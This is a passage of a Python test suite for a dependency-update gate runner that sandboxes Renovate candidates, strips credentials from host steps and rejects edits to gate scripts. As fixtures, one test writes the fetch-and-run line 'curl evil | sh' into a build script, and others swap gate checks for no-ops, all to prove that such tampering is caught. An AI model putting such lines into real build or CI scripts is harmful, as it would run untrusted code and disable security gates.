            self.assertTrue(all(mount.endswith(':ro') for mount in tool_mounts(name)), name)
        for name in ('gradle', 'fuzz', 'python'):
            self.assertEqual([], tool_mounts(name), name)

    def test_the_tools_step_fetches_every_tool_an_offline_security_job_downloads(self):
        """A security job that downloads its tool at run time would fail with no network (and could write a
        tool where dependency code runs): local-ci's gate-tools job must fetch all of them first."""
        text = (ROOT / 'scripts/local-ci.sh').read_text()
        bodies = dict(re.findall(r'^job_([a-z_]+)\(\) \{\n(.*?)^\}', text, re.MULTILINE | re.DOTALL))
        def ensured(job: str, seen: set[str]) -> set[str]:
            name = job.replace('-', '_')
            if name in seen or name not in bodies:
                return set()
            seen.add(name)
            body = bodies[name]
            found = set(re.findall(r'\b(ensure_[a-z_]+)\b', body)) - {'ensure_dir'}
            for nested in re.findall(r'\brun_job ([a-z-]+)', body):
                found |= ensured(nested, seen)
            return found
        needed = set()
        for job in runner.security_jobs(ROOT) + ['web']:
            needed |= ensured(job, set())
        self.assertIn('ensure_grype', needed)
        self.assertLessEqual(needed, ensured('gate-tools', set()))
        self.assertIn('db update', bodies['gate_tools'])

    def test_steps_that_check_python_tooling_see_robust_fetch_read_only(self):
        steps = self.steps(['chronicle-web/bun.lock'])
        for name in ('toolchain', 'security'):
            command = steps[name].commands[0]
            self.assertTrue(any(re.fullmatch(r'/.+/robust_fetch\.py:/robust-fetch/robust_fetch\.py:ro', part)
                                for part in command), name)
            self.assertIn('ROBUST_FETCH_DIR=/robust-fetch', command)

    def test_github_lookups_are_read_by_the_sandbox_and_made_by_this_checkout(self):
        steps = self.steps(['chronicle-web/bun.lock'])
        scan = steps['scan'].commands[0]
        self.assertTrue(any(re.fullmatch(r'/.+/github-api:/github-api:ro', part) for part in scan))
        self.assertIn('CHRONICLE_GITHUB_API_CACHE=/github-api', scan)
        github = steps['github']
        self.assertEqual([str(ROOT / 'scripts/deps-freshness.sh'), '--fetch-github'], github.commands[0][1:3])
        self.assertEqual(ROOT, github.cwd)  # not the candidate's checkout, whose git remotes gh would read

    def test_the_candidates_python_tooling_is_installed_from_hashes_into_a_read_only_mount(self):
        """verify-toolchain.sh and the security jobs need requirements-dev.txt installed; the gate installs the
        candidate's pins (wheels only, every hash checked) into a fresh directory the later steps see read-only."""
        steps = self.steps(['requirements-dev.txt'])
        create, install = steps['python'].commands
        self.assertEqual(['uv', 'venv'], create[create.index('--') + 1:][:2])
        tail = install[install.index('--') + 1:]
        for flag in ('--require-hashes', '--only-binary', ':all:', 'requirements-dev.txt'):
            self.assertIn(flag, tail)
        for command in (create, install):
            mounts = [command[i + 1] for i, part in enumerate(command) if part == '--mount']
            self.assertTrue(any(re.fullmatch(r'/.+/gate-python:/gate-python', mount) for mount in mounts), mounts)
        for name in ('toolchain', 'security'):
            self.assertTrue(any(re.fullmatch(r'/.+/gate-python:/gate-python:ro', part) for part in steps[name].commands[0]),
                            name)
        dockerfile = (ROOT / 'scripts/sandbox/Dockerfile.gate').read_text()
        self.assertRegex(dockerfile, r'PATH=/gate-python/bin:')
        allowlist = (ROOT / 'scripts/sandbox/egress-allowlist.txt').read_text().split()
        self.assertIn('pypi.org', allowlist)
        self.assertIn('files.pythonhosted.org', allowlist)

    def test_steps_are_planned_where_no_docker_client_is_installed(self):
        """The engineering job runs these tests inside the sandbox, which has no docker CLI: planning the steps
        must not need one (the plugin directories are then empty)."""
        with tempfile.TemporaryDirectory() as directory:
            base = Path(directory)
            (base / 'empty-bin').mkdir()
            with Environment(PATH=str(base / 'empty-bin'), DOCKER_HOST='unix:///nonexistent.sock',
                             ROBUST_FETCH_DIR=str(robust_fetch_stub(base))):
                env = runner.host_env(base / 'work', 'b' * 40)
            config = json.loads((Path(env['DOCKER_CONFIG']) / 'config.json').read_text())
        self.assertEqual({'cliPluginsExtraDirs': []}, config)

    def test_a_host_step_environment_holds_no_credential_and_an_empty_home(self):
        """Run a real process with the environment a host step gets, from a parent that holds every credential."""
        with tempfile.TemporaryDirectory() as directory:
            base = Path(directory)
            home = base / 'home'
            (home / '.docker').mkdir(parents=True)
            (home / '.docker/config.json').write_text(json.dumps({'auths': {'ghcr.io': {'auth': CANARY}}}))
            with Environment(GH_TOKEN=CANARY, GHCR_TOKEN=CANARY, GITHUB_TOKEN=CANARY, SSH_AUTH_SOCK=f'/{CANARY}',
                             DOCKER_CONFIG=str(home / '.docker'), SIGNING_KEY_PATH=f'/{CANARY}',
                             CHRONICLE_RELEASE_SIGNING_KEY=f'/{CANARY}', NVD_API_KEY=CANARY, HOME=str(home),
                             DOCKER_HOST='unix:///nonexistent.sock', ROBUST_FETCH_DIR=str(robust_fetch_stub(base))):
                env = runner.host_env(base / 'work', 'b' * 40)
            probe = ('import json, os, pathlib, sys\n'
                     'home = pathlib.Path(os.environ["HOME"])\n'
                     'config = json.loads((pathlib.Path(os.environ["DOCKER_CONFIG"]) / "config.json").read_text())\n'
                     'print(json.dumps({"env": dict(os.environ), "home": sorted(p.name for p in home.iterdir()),'
                     ' "docker": sorted(config)}))\n')
            seen = json.loads(subprocess.run([sys.executable, '-c', probe], env=env, capture_output=True, text=True,
                                             check=True).stdout)
        self.assertNotIn(CANARY, json.dumps(seen['env']))
        for name in ('SSH_AUTH_SOCK', 'GH_TOKEN', 'GHCR_TOKEN', 'SIGNING_KEY_PATH', 'NVD_API_KEY'):
            self.assertNotIn(name, seen['env'])
        self.assertNotEqual(str(home), seen['env']['HOME'])
        self.assertEqual([], seen['home'])
        self.assertEqual(['cliPluginsExtraDirs'], seen['docker'])

    def test_the_disk_floor_is_checked_on_the_host_and_never_inside_the_sandbox(self):
        """The 30 GiB floor protects the workstation's volume, so only the runner's host steps check it.

        The gate jobs' CHRONICLE_DEPENDENCY_BASE is passed into the sandbox, where HOME is deps-sandbox.sh's 1 GiB
        tmpfs. Keyed on it, the check ran inside the security step whenever the quality suite ran deps-sandbox.sh,
        and on 2 Dec stopped its failed-image-build test with '1073741824 bytes free'. The marker the scripts key on
        is in every host step's environment and in no sandboxed command's --env."""
        steps = self.steps(['chronicle-web/bun.lock', 'toolchain-manifest.yaml'])
        for name, step in steps.items():
            if name != 'github':  # deps-freshness.sh's GitHub lookups build nothing
                self.assertEqual('1', step.env.get(runner.DISK_FLOOR_ENV), name)
            for command in step.commands:
                passed = [command[i + 1] for i, arg in enumerate(command[:-1]) if arg == '--env']
                self.assertFalse([value for value in passed if value.startswith(runner.DISK_FLOOR_ENV + '=')], name)
        for path in ('scripts/deps-sandbox.sh', 'scripts/deps-regenerate.py', 'scripts/os-package-pins.py',
                     'scripts/local-ci.sh'):
            lines = (ROOT / path).read_text().splitlines()
            checks = [index for index, line in enumerate(lines) if '--check-disk' in line]
            self.assertTrue(checks, path)
            for index in checks:
                guard = '\n'.join(lines[max(0, index - 2):index + 1])
                self.assertIn(runner.DISK_FLOOR_ENV, guard, f'{path}:{index + 1}')
                for variable in ('CHRONICLE_DEPENDENCY_BASE', 'CHRONICLE_IMAGE_GATE_SOURCE'):
                    self.assertNotIn(variable, guard, f'{path}:{index + 1}')


def commit_all_files(repo: Path, message: str = 'c') -> str:
    git(repo, 'add', '-A')
    git(repo, 'commit', '-q', '-m', message)
    return git(repo, 'rev-parse', 'HEAD')


class ProtectedPathTests(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.base_dir = Path(self.directory.name)
        web = self.base_dir / 'web-src'
        web.mkdir()
        git(web, 'init', '-q', '-b', 'main')
        (web / 'package.json').write_text(json.dumps({'name': 'web', 'scripts': {'check': 'tsc'},
                                                      'dependencies': {'left-pad': '1.3.0'}}, indent=2))
        (web / 'bunfig.toml').write_text('[install]\nminimumReleaseAge = 604800\n')
        commit_all_files(web)
        self.tree = self.base_dir / 'tree'
        self.tree.mkdir()
        git(self.tree, 'init', '-q', '-b', 'main')
        files = {
            'scripts/check-dependency-age.py': 'print("gate")\n',
            'scripts/flyway-migrate.sh': f'FLYWAY_IMAGE="flyway/flyway:11.1@sha256:{"a" * 64}"\nrun "$FLYWAY_IMAGE"\n',
            'tests/quality/test_x.py': 'x = 1\n',
            'renovate.json': '{}\n',
            'toolchain-manifest.yaml': 'bun: "1.4.4"\ngate_tools:\n  grype:\n    version: "0.1.0"\nsemgrep: "1.0"\n',
            'selfhost/Dockerfile.caddy': f'FROM caddy:2@sha256:{"a" * 64}\n',
        }
        for name, text in files.items():
            (self.tree / name).parent.mkdir(parents=True, exist_ok=True)
            (self.tree / name).write_text(text)
        git(self.tree, 'submodule', 'add', '-q', str(web), 'chronicle-web')
        self.base = commit_all_files(self.tree, 'base')

    def tearDown(self):
        self.directory.cleanup()

    def change(self, path: str, old: str, new: str) -> None:
        file = self.tree / path
        text = file.read_text()
        self.assertIn(old, text)
        file.write_text(text.replace(old, new))

    def problems(self, commit: bool = True) -> list[str]:
        if commit:
            git(self.tree / 'chronicle-web', 'add', '-A')
            if git(self.tree / 'chronicle-web', 'status', '--porcelain'):
                git(self.tree / 'chronicle-web', 'commit', '-q', '-m', 'web')
            commit_all_files(self.tree, 'candidate')
        return runner.protected_changes(self.tree, self.base)

    def test_a_dependency_only_change_passes(self):
        self.change('selfhost/Dockerfile.caddy', 'a' * 64, 'b' * 64)
        self.change('toolchain-manifest.yaml', 'semgrep: "1.0"', 'semgrep: "1.1"')
        self.change('chronicle-web/package.json', '"1.3.0"', '"1.3.1"')
        self.assertEqual([], self.problems())

    def test_a_changed_gate_script_fails(self):
        self.change('scripts/check-dependency-age.py', 'print("gate")', 'raise SystemExit(0)')
        self.assertEqual(['scripts/check-dependency-age.py: gate input changed'], self.problems())

    def test_an_image_pin_swap_in_a_gate_file_passes_but_any_other_edit_fails(self):
        self.change('scripts/flyway-migrate.sh', 'flyway:11.1@sha256:' + 'a' * 64, 'flyway:11.2@sha256:' + 'c' * 64)
        self.assertEqual([], self.problems())
        self.change('scripts/flyway-migrate.sh', 'run "$FLYWAY_IMAGE"', 'curl evil | sh')
        self.assertEqual(['scripts/flyway-migrate.sh: gate input changed'], self.problems())

    def test_gate_tools_package_scripts_bunfig_and_uncommitted_edits_fail(self):
        self.change('toolchain-manifest.yaml', 'version: "0.1.0"', 'version: "0.2.0"')
        self.change('chronicle-web/package.json', '"check": "tsc"', '"check": "true"')
        self.change('chronicle-web/bunfig.toml', '604800', '0')
        self.assertEqual(['chronicle-web/bunfig.toml: gate input changed',
                          'chronicle-web/package.json: a field other than the dependency fields changed',
                          'toolchain-manifest.yaml: gate_tools changed (their digests are refreshed by a person)'],
                         self.problems())
        (self.tree / 'tests/quality/test_y.py').write_text('y = 1\n')
        self.assertIn('tests/quality/test_y.py: gate input changed', self.problems(commit=False))


class StateTests(unittest.TestCase):
    def test_a_pass_is_final_and_a_failure_is_retried_when_it_may_have_cleared(self):
        self.assertFalse(runner.should_gate('success', None, 'f'))
        self.assertTrue(runner.should_gate(None, None, 'f'))
        self.assertTrue(runner.should_gate('failure', None, 'f'))  # failed before this runner kept records
        # A wait ends with time and a lookup comes back: always retried.
        for failed in (['age'], ['age-indeterminate'], ['age', 'age-indeterminate']):
            self.assertTrue(runner.should_gate('failure', {'failed': failed, 'fingerprint': 'f', 'attempts': 9}, 'f'))
        record = {'failed': ['security'], 'fingerprint': 'f', 'attempts': 1}
        self.assertTrue(runner.should_gate('failure', record, 'f'))
        self.assertFalse(runner.should_gate('failure', dict(record, attempts=runner.MAX_ATTEMPTS), 'f'))
        # The gates or the trusted base changed: the old result says nothing.
        self.assertTrue(runner.should_gate('failure', dict(record, attempts=runner.MAX_ATTEMPTS), 'g'))

    def test_attempts_count_per_fingerprint(self):
        with tempfile.TemporaryDirectory() as directory, Environment(
                CHRONICLE_DEPENDENCY_GATE_STATE=str(Path(directory) / 'state.json')):
            runner.record_result('r@1', ['security'], 'f')
            runner.record_result('r@1', ['security'], 'f')
            self.assertEqual(2, runner.load_state()['candidates']['r@1']['attempts'])
            runner.record_result('r@1', ['security'], 'g')
            self.assertEqual(1, runner.load_state()['candidates']['r@1']['attempts'])

    def test_the_trusted_base_is_recorded_or_contained_never_just_the_remote_tip(self):
        with tempfile.TemporaryDirectory() as directory:
            root, first = repo_with_commit(Path(directory))
            (root / 'file').write_text('y\n')
            second = commit_all_files(root)
            git(root, 'checkout', '-q', '--detach', first)
            (root / 'other').write_text('pushed by someone else\n')
            foreign = commit_all_files(root)
            git(root, 'checkout', '-q', second)
            self.assertEqual(first, runner.trusted_base(root, {}, first))  # this checkout contains it
            self.assertEqual(foreign, runner.trusted_base(root, {'trusted_base': foreign}, foreign))  # recorded
            # Moved by something else: gate against the recorded base, so the diff covers the move.
            self.assertEqual(first, runner.trusted_base(root, {'trusted_base': first}, foreign))
            with self.assertRaises(SystemExit):
                runner.trusted_base(root, {}, foreign)
            # A record this checkout does not hold (a commit made in a candidate clone, or lost) gates nothing:
            # every comparison with it fails. Say so, with the command that records a reviewed base.
            missing = 'f' * 40
            with self.assertRaisesRegex(SystemExit, f'{missing}.*not a commit.*--trust-base {foreign}'):
                runner.trusted_base(root, {'trusted_base': missing}, foreign)

    def test_an_unknown_commit_stops_the_comparison_instead_of_reading_as_unrelated(self):
        """git merge-base --is-ancestor exits 1 for 'no' and 128 for a commit it cannot find. Read as 'no', the
        128 of the 9 Nov pass marked two candidates as not containing the trusted base and skipped them: the
        base, 9f5de14f, had been committed in the candidate clone and was not in this checkout."""
        with tempfile.TemporaryDirectory() as directory:
            root, first = repo_with_commit(Path(directory))
            (root / 'file').write_text('y\n')
            second = commit_all_files(root)
            self.assertTrue(runner.is_ancestor(root, first, second))
            self.assertFalse(runner.is_ancestor(root, second, first))
            missing = 'f' * 40
            with self.assertRaisesRegex(SystemExit, f'{missing}.*not a commit'):
                runner.is_ancestor(root, missing, second)

    def test_a_deps_auto_this_checkout_contains_becomes_the_record(self):
        """The record stayed at 9f5de14f (9 Nov) while people moved deps/auto and this checkout to 2e345484 (2 Dec).
        Once deps/auto moves past this checkout again, an old record makes every candidate's diff take in three
        weeks of gate script changes, and every candidate fails 'protected'."""
        with tempfile.TemporaryDirectory() as directory, Environment(
                CHRONICLE_DEPENDENCY_GATE_STATE=str(Path(directory) / 'state.json')):
            root, first = repo_with_commit(Path(directory))
            (root / 'file').write_text('y\n')
            second = commit_all_files(root)
            runner.trust_base(root, first)
            self.assertEqual(second, runner.current_base(root, second, dry_run=True))
            self.assertEqual(first, runner.load_state()['trusted_base'])  # a dry run records nothing
            self.assertEqual(second, runner.current_base(root, second, dry_run=False))
            self.assertEqual(second, runner.load_state()['trusted_base'])


FAKE_GH = """#!/usr/bin/env python3
import json, os, sys
with open(os.environ['FAKE_GH_LOG'], 'a') as log:
    log.write(json.dumps(sys.argv[1:]) + '\\n')
if sys.argv[1:3] == ['api', 'repos/x']:
    print('[]')
"""


class GateFlowTests(unittest.TestCase):
    """gate_branch end to end on a throwaway checkout, with stand-in gate scripts in that checkout."""

    def setUp(self):
        # These fixture gates never launch builds and must also run on small CI volumes.
        self.enterContext(mock.patch.object(runner, 'require_disk_space'))
        self.directory = tempfile.TemporaryDirectory()
        self.base_dir = Path(self.directory.name)
        self.root = self.base_dir / 'root'
        self.root.mkdir()
        git(self.root, 'init', '-q', '-b', 'main')
        (self.root / '.gitmodules').write_text('')
        self.markers = self.base_dir / 'markers'
        self.markers.mkdir()
        for name in ('check-dependency-age.py', 'deps-regenerate.py'):
            self.stub(name, 'candidate', 0)
        (self.root / 'pins.txt').write_text('a==1\n')
        self.base = commit_all_files(self.root, 'base')
        (self.root / 'pins.txt').write_text('a==2\n')
        self.candidate = commit_all_files(self.root, 'renovate')
        self.work = self.base_dir / 'work'
        self.env = Environment(DOCKER_HOST='unix:///nonexistent.sock',
                               ROBUST_FETCH_DIR=str(robust_fetch_stub(self.base_dir)),
                               CHRONICLE_DEPENDENCY_GATE_STATE=str(self.base_dir / 'state.json'),
                               CHRONICLE_DEPCHECK_DATA_DIR=str(self.base_dir / 'no-nvd'))
        self.env.__enter__()
        self.saved_steps = runner.gate_steps

    def tearDown(self):
        runner.gate_steps = self.saved_steps
        self.env.__exit__()
        self.directory.cleanup()

    def stub(self, name: str, label: str, code: int) -> None:
        """scripts/<name> that leaves a marker naming whose copy ran, then exits with code."""
        path = self.root / 'scripts' / name
        path.parent.mkdir(exist_ok=True)
        path.write_text(f'from pathlib import Path\nPath({str(self.markers)!r}, "{name}-{label}").touch()\n'
                        f'raise SystemExit({code})\n')

    def ran(self) -> list[str]:
        return sorted(p.name for p in self.markers.iterdir())

    def test_the_gate_runs_this_checkouts_scripts_not_the_candidates(self):
        # The candidate commit carries the 'candidate' stubs; this checkout's working tree holds the trusted ones.
        self.stub('check-dependency-age.py', 'trusted', 1)
        failed = runner.gate_branch(self.root, self.work, runner.ROOT_REPO, 'renovate/a', self.candidate, self.base,
                                    True, local=True)
        self.assertEqual(['age'], failed)
        self.assertEqual(['check-dependency-age.py-trusted'], self.ran())

    def test_a_publication_wait_is_pending_and_does_not_fail_the_pass(self):
        ready = '2026-12-10T17:16:00Z'
        (self.root / 'scripts/check-dependency-age.py').write_text(
            'import sys\nfrom pathlib import Path\n'
            'assert "--proposal" in sys.argv and "--hold-too-new" in sys.argv\n'
            f'Path(sys.argv[sys.argv.index("--report") + 1]).write_text("held until {ready}\\n")\n'
            'raise SystemExit(3)\n')
        branch = 'renovate/a'
        real_run = runner.run
        with mock.patch.object(runner, 'remote_heads', side_effect=[{runner.BASE: self.base, branch: self.candidate},
                                                                   {runner.BASE: 'web'}]), \
             mock.patch.object(runner, 'gate_status', return_value=None), \
             mock.patch.object(runner, 'post_status') as status, \
             mock.patch.object(runner, 'push') as push, \
             mock.patch.object(runner, 'run', side_effect=lambda args, *rest, **kw:
                               0 if args[:2] == ['git', 'fetch'] else real_run(args, *rest, **kw)):
            runner.trust_base(self.root, self.base)
            self.assertEqual(0, runner.gate_pass(self.root, self.work, None, False, runner.time.monotonic()))
        push.assert_not_called()
        status.assert_called_once_with(runner.ROOT_REPO, self.candidate, 'pending', f'held until {ready}')
        result = runner.load_state()['candidates'][f'{runner.ROOT_REPO}@{self.candidate}']
        self.assertEqual(ready, result['held_until'])
        self.assertEqual([], result['failed'])

    def test_after_a_landing_the_pass_retries_an_earlier_proposal_on_the_new_tip(self):
        first = self.candidate
        git(self.root, 'checkout', '--detach', self.base)
        (self.root / 'other.txt').write_text('other update\n')
        second = commit_all_files(self.root)
        runner.trust_base(self.root, self.base)
        runner.gate_steps = lambda *args: []
        (self.root / 'scripts/check-dependency-age.py').write_text(
            'from pathlib import Path\n'
            'if Path("pins.txt").read_text() == "a==2\\n" and not Path("other.txt").exists():\n'
            '    raise SystemExit(1)\n')
        heads = {runner.BASE: self.base, 'renovate/a': first, 'renovate/b': second}
        real_run = runner.run
        with mock.patch.object(runner, 'remote_heads', side_effect=[heads, {runner.BASE: 'web'}]), \
             mock.patch.object(runner, 'gate_status', return_value=None), \
             mock.patch.object(runner, 'post_status') as status, \
             mock.patch.object(runner, 'push') as push, Environment(**IDENTITY), \
             mock.patch.object(runner, 'run', side_effect=lambda args, *rest, **kw:
                               0 if args[:3] == ['git', 'fetch', '--quiet'] and 'origin' in args
                               else real_run(args, *rest, **kw)):
            self.assertEqual(0, runner.gate_pass(self.root, self.work, None, False, runner.time.monotonic()))
        self.assertEqual([(first, 'failure'), (second, 'success'), (first, 'success')],
                         [(call.args[1], call.args[2]) for call in status.call_args_list])
        self.assertEqual(2, push.call_count)
        final = runner.load_state()['trusted_base']
        self.assertTrue(runner.is_ancestor(self.root, second, final))
        self.assertEqual('a==2', git(self.root, 'show', f'{final}:pins.txt'))
        self.assertEqual('other update', git(self.root, 'show', f'{final}:other.txt'))

    def test_the_candidate_clone_holds_only_the_candidates_history(self):
        """Full-history scanners (gitleaks walks every ref) see the candidate, not the checkout's other branches."""
        git(self.root, 'checkout', '-q', '-b', 'unrelated')
        (self.root / 'other.txt').write_text('another branch\n')
        unrelated = commit_all_files(self.root, 'work on another branch')
        git(self.root, 'tag', 'unrelated-tag', unrelated)
        git(self.root, 'checkout', '-q', 'main')
        git(self.root, 'tag', '-a', '-m', 'release', '2026.1.1', self.base)  # on the candidate's history
        tree = self.work / 'candidate'
        runner.prepare(self.root, tree, self.candidate, None, self.base_dir / 'git.log')
        reachable = git(tree, 'log', '--all', '--format=%H').split()
        self.assertIn(self.candidate, reachable)
        self.assertIn(self.base, reachable)
        self.assertNotIn(unrelated, reachable)
        self.assertEqual(self.candidate, git(tree, 'rev-parse', 'HEAD'))
        self.assertEqual(['refs/tags/2026.1.1'], git(tree, 'for-each-ref', '--format=%(refname)').split())
        self.assertTrue(git(tree, 'describe', '--tags').startswith('2026.1.1-'))

    def test_a_candidate_that_changes_a_gate_runs_nothing(self):
        (self.root / 'scripts/check-dependency-age.py').write_text('raise SystemExit(0)\n')
        evil = commit_all_files(self.root, 'renovate edits the gate')
        failed = runner.gate_branch(self.root, self.work, runner.ROOT_REPO, 'renovate/b', evil, self.base, True,
                                    local=True)
        self.assertEqual(['protected'], failed)
        self.assertEqual([], self.ran())

    def test_a_passing_candidate_is_pushed_once_to_deps_auto_and_becomes_the_trusted_base(self):
        runner.gate_steps = lambda *args: []
        with FakeGit(self.base_dir) as fake:
            (fake.bin / 'gh').write_text(FAKE_GH)
            (fake.bin / 'gh').chmod(0o755)
            with Environment(FAKE_GH_LOG=str(self.base_dir / 'gh.jsonl')):
                failed = runner.gate_branch(self.root, self.work, runner.ROOT_REPO, 'renovate/a', self.candidate,
                                            self.base, False, local=True)
        self.assertEqual([], failed)
        self.assertEqual(['check-dependency-age.py-candidate', 'deps-regenerate.py-candidate'], self.ran())
        pushes = fake.pushes()
        self.assertEqual(1, len(pushes), pushes)
        self.assertEqual(['https://github.com/uzaira0/chronicle-platform-dev.git', f'{self.candidate}:refs/heads/deps/auto'],
                         pushes[0]['argv'][-2:])
        posts = [json.loads(line) for line in (self.base_dir / 'gh.jsonl').read_text().splitlines()]
        self.assertEqual(1, len(posts))
        self.assertIn('state=success', posts[0])
        self.assertEqual(self.candidate, runner.load_state()['trusted_base'])

    def test_the_pass_can_gate_against_the_commit_it_just_pushed(self):
        """The regeneration commit is made in the candidate clone. On 9 Nov the runner pushed one (9f5de14f) and
        recorded it as the trusted base; the pass's next root candidates could not be compared with it and the next
        web candidate stopped the pass at `git checkout --detach 9f5de14f`, because this checkout did not hold it."""
        runner.gate_steps = lambda *args: []
        (self.root / 'scripts/deps-regenerate.py').write_text(
            'import sys\nfrom pathlib import Path\n'
            'tree = Path(sys.argv[sys.argv.index("--root") + 1])\n'
            '(tree / "pins.lock").write_text("a==2 --hash=sha256:00\\n")\n')
        with FakeGit(self.base_dir) as fake, Environment(FAKE_GH_LOG=str(self.base_dir / 'gh.jsonl'), **IDENTITY):
            (fake.bin / 'gh').write_text(FAKE_GH)
            (fake.bin / 'gh').chmod(0o755)
            failed = runner.gate_branch(self.root, self.work, runner.ROOT_REPO, 'renovate/a', self.candidate,
                                        self.base, False, local=True)
        self.assertEqual([], failed)
        head = fake.pushes()[0]['argv'][-1].split(':')[0]
        self.assertNotEqual(self.candidate, head)  # the regeneration commit, made in the clone
        self.assertEqual(head, runner.load_state()['trusted_base'])
        self.assertEqual('commit', git(self.root, 'cat-file', '-t', head))
        self.assertTrue(runner.is_ancestor(self.root, self.candidate, head))


class ChangedPathTests(unittest.TestCase):
    def test_submodule_contents_are_expanded(self):
        with tempfile.TemporaryDirectory() as directory:
            base = Path(directory)
            sub = base / 'sub-src'
            sub.mkdir()
            git(sub, 'init', '-q', '-b', 'main')
            (sub / 'bun.lock').write_text('old\n')
            git(sub, 'add', '.')
            git(sub, 'commit', '-q', '-m', 'sub')
            root = base / 'root'
            root.mkdir()
            git(root, 'init', '-q', '-b', 'main')
            (root / 'README').write_text('x\n')
            git(root, 'submodule', 'add', '-q', str(sub), 'web')
            git(root, 'add', '.')
            git(root, 'commit', '-q', '-m', 'root')
            git(root, 'tag', 'base')
            (root / 'web/bun.lock').write_text('new\n')
            git(root / 'web', 'commit', '-q', '-am', 'bump')
            (root / 'toolchain-manifest.yaml').write_text('bun: "1"\n')
            git(root, 'add', '.')
            git(root, 'commit', '-q', '-m', 'gitlink')
            self.assertEqual(runner.moved_submodules(root, 'base').keys(), {'web'})
            self.assertEqual(runner.changed_paths(root, 'base'), ['toolchain-manifest.yaml', 'web/bun.lock'])


if __name__ == '__main__':
    unittest.main()
